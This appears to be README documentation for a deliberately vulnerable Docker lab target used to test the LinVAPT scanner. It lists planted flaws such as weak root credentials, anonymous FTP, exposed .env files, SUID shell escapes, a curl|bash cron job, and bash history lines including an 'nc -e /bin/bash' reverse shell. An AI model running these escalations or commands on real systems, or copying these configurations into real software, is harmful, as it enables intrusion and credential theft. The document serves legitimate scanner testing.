# Vulnerable Lab Container

The LinVAPT project includes a deliberately vulnerable Docker container (`Dockerfile.target`) running Rocky Linux 9. It is pre-configured with 16+ intentional security vulnerabilities for testing scanner coverage and practising VAPT techniques.

> **WARNING**: This container is intentionally insecure. Never expose it on a public network or in any production environment. Use only in an isolated lab network.

---

## Starting the Lab

```bash
# Build and start the target container
docker compose up -d target

# Verify it is running
docker compose ps

# Check target IP (should be 172.28.0.10)
docker compose exec target hostname -I
```

Services that start automatically:
- SSH on port 22 (host: 2222)
- vsftpd on port 21 (host: 2121)
- nginx on ports 80/443 (host: 8088/8443)
- MariaDB on port 3306 (host: 3307)
- Redis on port 6379 (host: 6380)

---

## Accessing the Target

```bash
# SSH (via Docker network — from scanner container)
ssh root@172.28.0.10              # password: toor

# SSH (via host port forwarding — from your workstation)
ssh -p 2222 root@localhost        # password: toor

# FTP (anonymous)
ftp 172.28.0.10                   # user: anonymous, no password

# Web
curl http://172.28.0.10/          # lists directory
curl http://172.28.0.10/.env      # exposes credentials

# MySQL (no password)
mysql -h 172.28.0.10 -u root

# Redis (no auth)
redis-cli -h 172.28.0.10
```

---

## Planted Vulnerabilities

### 1. Weak SSH Root Password + PermitRootLogin
- **Root password**: `toor`
- **sshd_config**: `PermitRootLogin yes`, `PasswordAuthentication yes`
- **Severity**: CRITICAL
- **Detection**: UserActivityScanner, AnomalyDetector (if logins occur)

### 2. Weak User Credentials + NOPASSWD Sudo
- User `admin` with password `admin123`
- Sudoers rule: `admin ALL=(ALL) NOPASSWD: ALL`
- **Severity**: CRITICAL (sudo) / HIGH (weak password)
- **Detection**: PrivEscScanner (sudoers check)

### 3. Anonymous FTP with Exposed Database Dump
- vsftpd: `anonymous_enable=YES`, `anon_upload_enable=YES`
- `/var/ftp/pub/backup.sql` — contains usernames, passwords, API keys
- `/var/ftp/pub/uploads/` is world-writable (file upload possible)
- **Severity**: CRITICAL (backup.sql) / HIGH (anonymous FTP)
- **Detection**: PortScanner (FTP port), FileExposureScanner (backup.sql)

### 4. Sensitive Files in Web Root
- `/var/www/html/.env` — database credentials, AWS keys, Stripe key
- `/var/www/html/config.php.bak` — PHP config backup with passwords
- `/var/www/html/backup.sql` — database dump
- Nginx `autoindex on` — directory listing enabled
- **Severity**: CRITICAL
- **Detection**: FileExposureScanner (all three files)

### 5. Weak SSL/TLS Configuration
- Self-signed certificate with 1024-bit RSA key
- nginx configured with `SSLv3 TLSv1 TLSv1.1 TLSv1.2` all enabled
- Weak cipher suite: `ALL:!aNULL:!eNULL:RC4+SHA:+HIGH:+MEDIUM:+LOW:+SSLv2:+EXP`
- **Severity**: CRITICAL (SSLv3/POODLE), HIGH (cert, RC4, BEAST)
- **Detection**: SSLScanner (testssl.sh)

### 6. MySQL with No Root Password
- MariaDB bound to `0.0.0.0:3306`
- Root account has no password
- **Severity**: CRITICAL
- **Detection**: PortScanner (flags port 3306)

### 7. Redis with No Authentication
- Redis bound to `0.0.0.0:6379`, `protected-mode no`
- No `requirepass` set
- **Severity**: CRITICAL
- **Detection**: PortScanner (flags port 6379)

### 8. SUID Bits on Dangerous Binaries
- `/usr/bin/find` — SUID (`find . -exec /bin/bash -p \;`)
- `/usr/bin/python3` — SUID (`python3 -c "import os; os.setuid(0); os.system('/bin/bash')"`)
- `/usr/bin/vim` — SUID (`vim -c ':!/bin/bash'`)
- `/usr/bin/nano` — SUID
- **Severity**: CRITICAL
- **Detection**: PrivEscScanner (GTFOBins SUID check)

### 9. World-Readable /etc/shadow
- `/etc/shadow` permissions: `644` (normally `640` or less)
- Contains root and user password hashes
- **Severity**: CRITICAL
- **Detection**: FileExposureScanner, PrivEscScanner

### 10. Suspicious Cron Job (curl|bash)
- `/etc/cron.d/maintenance` contains `curl -s http://... | bash`
- `/etc/cron.d/` is world-writable (`chmod 777`)
- **Severity**: CRITICAL (cron persistence), HIGH (writable cron)
- **Detection**: AnomalyDetector (cron anomalies), PrivEscScanner (writable cron)

### 11. PATH Hijacking Vulnerability
- `/root/.bashrc` and `.bash_profile` set `PATH=/tmp/bin:/usr/...`
- `/tmp/bin/` exists and is world-writable
- A writable directory appears before system directories
- **Severity**: HIGH
- **Detection**: PrivEscScanner (PATH hijack check)

### 12. Risky Bash History
- `/root/.bash_history` contains:
  - `curl http://... | bash`
  - `nc -e /bin/bash 192.168.1.100 4444`
  - `base64 -d ... | bash`
  - `history -c`
  - `cat /etc/shadow`
  - MySQL command with password in argument
- **Severity**: CRITICAL / HIGH
- **Detection**: UserActivityScanner (history patterns)

### 13. Fake Cryptominer in /tmp
- `/tmp/xmrig` — executable shell script named after popular cryptominer
- `/tmp/cleanup.sh` — script that beacons to a remote host
- **Severity**: HIGH
- **Detection**: AnomalyDetector (tmp executables)

### 14. Excessive SSH Authorized Keys for Root
- `/root/.ssh/authorized_keys` contains 8 fake keys
- **Severity**: HIGH
- **Detection**: UserActivityScanner (root authorized_keys check)

### 15. World-Readable AWS Credentials
- `/root/.aws/credentials` with fake AWS access keys
- Permissions: `644` (normally `600`)
- **Severity**: CRITICAL
- **Detection**: UserActivityScanner (credential files), FileExposureScanner (world-readable check)

### 16. Python3 with cap_setuid Capability
- `python3` has `cap_setuid+ep` capability
- Allows Python to set UID 0 without being SUID
- **Severity**: HIGH
- **Detection**: PrivEscScanner (capabilities check)

---

## Expected Scan Results

Running `linvapt scan --all --remote targets.txt` against the lab target should produce approximately:

| Severity | Expected Count |
|----------|---------------|
| CRITICAL | 15–25 |
| HIGH | 20–35 |
| MEDIUM | 10–20 |
| LOW | 5–15 |
| **Total** | **~50–95** |

Exact counts vary by which tools (nmap, lynis, testssl.sh) are installed on the target and which modules are enabled.

---

## Stopping the Lab

```bash
# Stop target container
docker compose stop target

# Remove container (preserves image)
docker compose rm -f target

# Remove everything including image
docker compose down --rmi local
```
